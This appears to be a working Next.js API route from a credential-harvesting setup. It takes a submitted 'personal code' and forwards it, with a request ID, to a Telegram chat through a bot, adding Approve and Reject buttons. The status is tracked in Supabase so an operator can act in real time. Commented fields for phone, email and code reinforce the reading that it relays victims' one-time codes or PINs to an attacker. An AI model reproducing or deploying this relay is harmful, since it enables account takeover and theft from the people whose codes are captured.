import { NextRequest, NextResponse } from "next/server";
import { supabaseAdmin } from "@/lib/supabase";

function escapeMarkdown(text: string) {
  return text.replace(/[_*[\]()~`>#+\-=|{}.!]/g, "\\$&");
}
export const runtime = "nodejs";
export async function POST(req: NextRequest) {
  // Console.log("API HIT");
  const TELEGRAM_BOT_TOKEN_R = process.env.TELEGRAM_BOT_TOKEN_R!;
  const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID!;
  const telegramTable =
    process.env.SUPABASE_TELEGRAM_TABLE || "telegram_requests";

  // const { fullPhone, storedEmail, code } = await req.json();
  const body = await req.json();
  const requestId = body.requestId || crypto.randomUUID();

  // const parsed = needCodeSchema.parse(body);

  // Console.log("Valid data:", body);

  const message = `
🔐 *New Personal Code*

📱 *Personal Code:* \`${escapeMarkdown(body.personalCode || "N/A")}\`
🆔 *Request ID:* \`${escapeMarkdown(requestId)}\`

⏱ *Time:* ${new Date().toLocaleString()}
`;

  try {
    const { error: pendingErr } = await supabaseAdmin
      .from(telegramTable)
      .upsert(
        {
          request_id: requestId,
          status: "pending",
          updated_at: new Date().toISOString(),
        },
        { onConflict: "request_id" },
      );

    if (pendingErr) {
      return NextResponse.json(
        { error: "Failed to create Telegram request", detail: pendingErr },
        { status: 500 },
      );
    }

    const telegramRes = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN_R}/sendMessage`,
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: message,
          parse_mode: "Markdown",
          disable_web_page_preview: true,
          reply_markup: requestId
            ? {
                inline_keyboard: [
                  [
                    {
                      text: "✅ Approve",
                      callback_data: `approve:${requestId}`,
                    },
                    {
                      text: "❌ Reject",
                      callback_data: `reject:${requestId}`,
                    },
                  ],
                ],
              }
            : undefined,
        }),
      },
    );

    if (!telegramRes.ok) {
      const errorText = await telegramRes.text();
      return NextResponse.json(
        { error: "Failed to send to Telegram", detail: errorText },
        { status: 500 },
      );
    }

    return NextResponse.json({ success: true, requestId });
  } catch (err) {
    return NextResponse.json(
      { error: "Internal Server Error", detail: err },
      { status: 500 },
    );
  }
}
